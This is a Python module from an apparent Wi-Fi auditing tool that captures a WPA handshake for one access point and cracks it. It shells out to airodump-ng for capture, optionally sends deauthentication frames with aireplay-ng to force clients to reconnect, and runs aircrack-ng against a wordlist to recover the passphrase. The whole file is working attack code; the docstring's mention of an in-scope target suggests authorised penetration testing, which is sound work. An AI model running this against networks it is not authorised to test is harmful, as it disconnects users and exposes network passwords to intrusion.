"""Capture a WPA handshake for one AP and run aircrack-ng against a wordlist.

This is the I/O edge: it shells out to the aircrack-ng suite. Injection (deauth)
needs an injection-capable adapter in monitor mode and an in-scope target.
"""
from __future__ import annotations

import logging
import subprocess
import time
from pathlib import Path

from .scan import AP

__all__ = ["capture_and_crack", "AircrackMissing"]

logger = logging.getLogger(__name__)

_DEAUTH_SETTLE_SECONDS = 5  # let airodump lock onto the AP before deauthing


class AircrackMissing(RuntimeError):
    """Raised when the aircrack-ng suite is not installed."""


def _deauth(bssid: str, iface: str, count: int) -> None:
    """Send `count` deauth frames to force a client to reconnect."""
    logger.info("Sending %d deauth frame(s) to %s", count, bssid)
    subprocess.run(["aireplay-ng", "--deauth", str(count), "-a", bssid, iface],
                   check=False)


def capture_and_crack(ap: AP, iface: str, wordlist: str, seconds: int,
                      deauth: int = 0) -> Path:
    """Capture ~`seconds` of traffic for one AP (optionally deauthing to force a
    handshake), then run aircrack-ng. Returns the capture file path.

    Raises AircrackMissing if the suite is not installed."""
    cap_prefix = f"handshake_{ap.bssid.replace(':', '')}"
    logger.info("Capturing %s (%s) ch%s for ~%ds",
                ap.essid, ap.bssid, ap.channel, seconds)
    try:
        dump = subprocess.Popen(
            ["airodump-ng", "-c", ap.channel, "--bssid", ap.bssid,
             "-w", cap_prefix, "--output-format", "pcap", iface],
        )
    except FileNotFoundError as exc:
        raise AircrackMissing("airodump-ng not found; install aircrack-ng") from exc

    try:
        if deauth > 0:
            time.sleep(_DEAUTH_SETTLE_SECONDS)
            _deauth(ap.bssid, iface, deauth)
        dump.wait(timeout=seconds)
    except subprocess.TimeoutExpired:
        dump.terminate()

    cap = Path(f"{cap_prefix}-01.cap")
    logger.info("Running aircrack-ng on %s", cap)
    subprocess.run(["aircrack-ng", "-w", wordlist, "-b", ap.bssid, str(cap)],
                   check=False)
    return cap
